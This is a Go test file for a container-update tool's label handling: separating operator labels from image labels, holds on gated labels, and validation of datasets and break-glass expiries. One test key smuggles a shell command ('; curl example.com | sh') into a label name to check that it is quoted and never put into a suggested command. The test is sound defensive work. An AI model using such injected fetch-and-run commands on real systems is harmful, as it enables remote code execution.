package docker

import (
	"encoding/json"
	"reflect"
	"strings"
	"testing"
)

func TestOperatorLabels(t *testing.T) {
	container := map[string]string{
		"com.docker.compose.project":         "media",      // not bulwark: kept
		"bulwark.verify.break-glass":         "image says", // same as image: dropped
		"bulwark.verify.break-glass-expires": "2099-01-01T00:00:00Z",
		"bulwark.hook.pre-update":            "/hooks/mine.sh", // differs from image: operator's
		"bulwark.hook.rollback":              "/hooks/r.sh",    // same as image: dropped AND held
		"bulwark.snapshot.dataset":           "tank/app",       // image has none: operator's
		"bulwark.risk":                       "review",         // image may ask: kept
		"bulwark.enable":                     "false",          // same as image: dropped AND held
	}
	image := map[string]string{
		"com.docker.compose.project":         "media",
		"bulwark.verify.break-glass":         "image says",
		"bulwark.verify.break-glass-expires": "2099-01-01T00:00:00Z",
		"bulwark.hook.pre-update":            "/hooks/theirs.sh",
		"bulwark.hook.rollback":              "/hooks/r.sh",
		"bulwark.risk":                       "review",
		"bulwark.enable":                     "false",
	}
	src := OperatorLabels(container, image)
	want := map[string]string{
		"com.docker.compose.project": "media",
		"bulwark.hook.pre-update":    "/hooks/mine.sh",
		"bulwark.snapshot.dataset":   "tank/app",
		"bulwark.risk":               "review",
	}
	if !reflect.DeepEqual(src.Labels, want) {
		t.Errorf("Labels = %v\nwant %v", src.Labels, want)
	}
	wantRemoved := []string{"bulwark.enable", "bulwark.hook.rollback", "bulwark.verify.break-glass", "bulwark.verify.break-glass-expires"}
	if !reflect.DeepEqual(src.Removed, wantRemoved) {
		t.Errorf("Removed = %v, want %v", src.Removed, wantRemoved)
	}
	// A dropped hook or opt-out holds the container; a dropped break-glass
	// does not (the gate simply never sees it).
	if len(src.Problems) != 2 ||
		!strings.Contains(src.Problems[0], "bulwark.enable") ||
		!strings.Contains(src.Problems[1], "bulwark.hook.rollback") {
		t.Errorf("Problems = %v, want holds for bulwark.enable and bulwark.hook.rollback", src.Problems)
	}
	if _, ok := container["bulwark.verify.break-glass"]; !ok {
		t.Error("OperatorLabels must not mutate its input")
	}
}

func TestOperatorLabels_ImageOptInDropped(t *testing.T) {
	src := OperatorLabels(map[string]string{"bulwark.enable": "true"}, map[string]string{"bulwark.enable": "true"})
	if _, ok := src.Labels["bulwark.enable"]; ok || len(src.Removed) != 1 || len(src.Problems) != 0 {
		t.Fatalf("an image cannot opt itself in (and that needs no hold): %+v", src)
	}
}

func TestOperatorLabels_OperatorBlanksImageHook(t *testing.T) {
	src := OperatorLabels(
		map[string]string{"bulwark.hook.pre-update": ""},
		map[string]string{"bulwark.hook.pre-update": "/hooks/theirs.sh"})
	if v, ok := src.Labels["bulwark.hook.pre-update"]; !ok || v != "" || len(src.Problems) != 0 {
		t.Fatalf("an operator \"\" must override the image's hook without a hold: %+v", src)
	}
}

func TestOperatorLabels_NilImageLabels(t *testing.T) {
	src := OperatorLabels(map[string]string{"bulwark.verify.break-glass": "r"}, nil)
	if src.Labels["bulwark.verify.break-glass"] != "r" || len(src.Removed) != 0 {
		t.Fatalf("an image with no labels cannot have supplied any: %+v", src)
	}
}

func TestWithoutLabels(t *testing.T) {
	cfg := CreateContainerConfig{Config: []byte(`{"Image":"x","Env":["A=1"],"Labels":{"bulwark.verify.break-glass":"r","keep":"1"}}`)}
	got, err := WithoutLabels(cfg, []string{"bulwark.verify.break-glass", "absent"})
	if err != nil {
		t.Fatal(err)
	}
	var m struct {
		Image  string
		Env    []string
		Labels map[string]string
	}
	if err := json.Unmarshal(got.Config, &m); err != nil {
		t.Fatal(err)
	}
	if m.Image != "x" || len(m.Env) != 1 || !reflect.DeepEqual(m.Labels, map[string]string{"keep": "1"}) {
		t.Fatalf("WithoutLabels = %s", got.Config)
	}
	// No keys, no labels, null labels: unchanged.
	for _, c := range []string{`{"Image":"x"}`, `{"Image":"x","Labels":null}`} {
		in := CreateContainerConfig{Config: []byte(c)}
		out, err := WithoutLabels(in, []string{"k"})
		if err != nil || string(out.Config) != c {
			t.Errorf("%s: got %s, %v", c, out.Config, err)
		}
	}
	if out, _ := WithoutLabels(cfg, nil); string(out.Config) != string(cfg.Config) {
		t.Error("no keys must leave the config unchanged")
	}
	if _, err := WithoutLabels(CreateContainerConfig{Config: []byte(`{`)}, []string{"k"}); err == nil {
		t.Error("malformed Config must error")
	}
	if _, err := WithoutLabels(CreateContainerConfig{Config: []byte(`{"Labels":[1]}`)}, []string{"k"}); err == nil {
		t.Error("malformed Labels must error")
	}
}

func TestGatedLabels(t *testing.T) {
	got := GatedLabels(map[string]string{
		"bulwark.risk":               "review",
		"bulwark.enable":             "false",
		"bulwark.verify.break-glass": "r",
		"bulwark.hook.rollback":      "/hooks/x",
		"other":                      "x",
	})
	want := []string{"bulwark.enable", "bulwark.hook.rollback", "bulwark.verify.break-glass"}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("GatedLabels = %v, want %v", got, want)
	}
}

func TestParseLabels_TrustProblems(t *testing.T) {
	cases := []struct {
		name    string
		labels  map[string]string
		problem string // substring; "" means no problem expected
	}{
		{"dash dataset", map[string]string{"bulwark.snapshot.dataset": "-r"}, "would be read as an option"},
		{"dash dataset after space", map[string]string{"bulwark.snapshot.dataset": "  -o x"}, "would be read as an option"},
		{"control char dataset", map[string]string{"bulwark.snapshot.dataset": "tank/a\nb"}, "control character"},
		{"good dataset", map[string]string{"bulwark.snapshot.dataset": "tank/docker/app"}, ""},
		{"blank dataset is unset", map[string]string{"bulwark.snapshot.dataset": " "}, ""},
		{"break-glass no expiry", map[string]string{"bulwark.verify.break-glass": "r"}, "break-glass must expire"},
		{"break-glass bad expiry", map[string]string{"bulwark.verify.break-glass": "r", "bulwark.verify.break-glass-expires": "tomorrow"}, "not an RFC3339"},
		{"expiry without reason", map[string]string{"bulwark.verify.break-glass-expires": "2026-01-02T15:04:05Z"}, "without bulwark.verify.break-glass"},
		{"empty break-glass", map[string]string{"bulwark.verify.break-glass": ""}, ""},
		{"valid break-glass", map[string]string{"bulwark.verify.break-glass": "r", "bulwark.verify.break-glass-expires": "2026-12-01T15:04:05Z"}, ""},
		// An expiry that has passed is a normal end of life, not a problem.
		{"past break-glass", map[string]string{"bulwark.verify.break-glass": "r", "bulwark.verify.break-glass-expires": "2000-01-02T15:04:05Z"}, ""},
		{"far-future break-glass", map[string]string{"bulwark.verify.break-glass": "r", "bulwark.verify.break-glass-expires": "2999-01-01T00:00:00Z"}, "days ahead"},
		{"both blanked", map[string]string{"bulwark.verify.break-glass": "", "bulwark.verify.break-glass-expires": " "}, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := ParseLabels(tc.labels)
			joined := strings.Join(got.Problems, "; ")
			if tc.problem == "" {
				if len(got.Problems) != 0 {
					t.Fatalf("unexpected problems: %s", joined)
				}
				return
			}
			if !strings.Contains(joined, tc.problem) {
				t.Fatalf("problems %q do not mention %q", joined, tc.problem)
			}
		})
	}
	if ds := ParseLabels(map[string]string{"bulwark.snapshot.dataset": "-r"}).SnapshotDataset; ds != "" {
		t.Fatalf("an invalid dataset must not be exposed: %q", ds)
	}
}

func TestIsTrustLabel(t *testing.T) {
	for k, want := range map[string]bool{
		"bulwark.enable":                     true,
		"bulwark.hook.pre-update":            true,
		"bulwark.hook.anything":              true,
		"bulwark.snapshot.dataset":           true,
		"bulwark.snapshot.auto":              true,
		"bulwark.verify.break-glass":         true,
		"bulwark.verify.break-glass-expires": true,
		"bulwark.risk":                       false,
		"bulwark.health.timeout":             false,
		"com.docker.compose.project":         false,
		"bulwark.enabled":                    false,
	} {
		if got := IsTrustLabel(k); got != want {
			t.Errorf("IsTrustLabel(%q) = %v, want %v", k, got, want)
		}
	}
}

func TestRecordedLabels(t *testing.T) {
	labels := map[string]string{
		"com.docker.compose.project":         "media",
		"bulwark.risk":                       "review",         // not a trust label: kept
		"bulwark.health.timeout":             "60s",            // not a trust label: kept
		"bulwark.hook.pre-update":            "/hooks/mine.sh", // recorded, same value: kept
		"bulwark.hook.rollback":              "/hooks/old.sh",  // recorded with another value: dropped, held
		"bulwark.snapshot.dataset":           "tank/app",       // not recorded: dropped, held
		"bulwark.verify.break-glass":         "carried over",   // not recorded: dropped, held
		"bulwark.verify.break-glass-expires": "2099-01-01T00:00:00Z",
		"bulwark.enable":                     "true", // not recorded: dropped, no hold
		"bulwark.hook.post-update":           "",     // empty grants nothing: kept
	}
	recorded := map[string]string{
		"bulwark.hook.pre-update": "/hooks/mine.sh",
		"bulwark.hook.rollback":   "/hooks/new.sh",
		"bulwark.snapshot.auto":   "true", // recorded but absent: grants nothing
	}
	src := RecordedLabels(labels, recorded)
	want := map[string]string{
		"com.docker.compose.project": "media",
		"bulwark.risk":               "review",
		"bulwark.health.timeout":     "60s",
		"bulwark.hook.pre-update":    "/hooks/mine.sh",
		"bulwark.hook.post-update":   "",
	}
	if !reflect.DeepEqual(src.Labels, want) {
		t.Errorf("Labels = %v\nwant %v", src.Labels, want)
	}
	wantRemoved := []string{"bulwark.enable", "bulwark.hook.rollback", "bulwark.snapshot.dataset", "bulwark.verify.break-glass", "bulwark.verify.break-glass-expires"}
	if !reflect.DeepEqual(src.Removed, wantRemoved) {
		t.Errorf("Removed = %v, want %v", src.Removed, wantRemoved)
	}
	if len(src.Problems) != 4 {
		t.Fatalf("Problems = %v, want one hold per dropped label except bulwark.enable=true", src.Problems)
	}
	for _, p := range src.Problems {
		if strings.Contains(p, "/hooks/old.sh") || strings.Contains(p, "carried over") || strings.Contains(p, "tank/app") {
			t.Errorf("a hold message must not echo the (possibly image-supplied) value: %q", p)
		}
	}
	if _, ok := labels["bulwark.snapshot.dataset"]; !ok {
		t.Error("RecordedLabels must not mutate its input")
	}
}

func TestRecordedLabels_NothingRecordedDropsEveryTrustLabel(t *testing.T) {
	labels := map[string]string{
		"bulwark.enable":          "false",
		"bulwark.hook.pre-update": "/hooks/backup.sh",
		"bulwark.risk":            "breaking",
	}
	src := RecordedLabels(labels, nil)
	if !reflect.DeepEqual(src.Labels, map[string]string{"bulwark.risk": "breaking"}) {
		t.Errorf("Labels = %v", src.Labels)
	}
	// An unrecorded opt-out holds (it must not turn into an update) and so
	// does an unrecorded hook (it must not be skipped).
	if len(src.Problems) != 2 {
		t.Errorf("Problems = %v, want 2 holds", src.Problems)
	}
}

// An unknown key under a trust prefix may come from an image: it is dropped
// and held, but never pasted into a suggested command.
func TestRecordedLabels_UnknownKeyNotSuggested(t *testing.T) {
	k := "bulwark.hook.x; curl example.com | sh #"
	src := RecordedLabels(map[string]string{k: "/hooks/a"}, nil)
	if len(src.Problems) != 1 || strings.Contains(src.Problems[0], "labels trust") {
		t.Fatalf("Problems = %v, want one hold with no suggested command", src.Problems)
	}
	if !strings.Contains(src.Problems[0], `"bulwark.hook.x; curl example.com | sh #"`) {
		t.Fatalf("the unknown key must be quoted: %v", src.Problems)
	}
	known := RecordedLabels(map[string]string{"bulwark.hook.rollback": "/hooks/a"}, nil)
	if len(known.Problems) != 1 || !strings.Contains(known.Problems[0], "labels trust --data-dir") {
		t.Fatalf("a known key gets the suggested command: %v", known.Problems)
	}
}
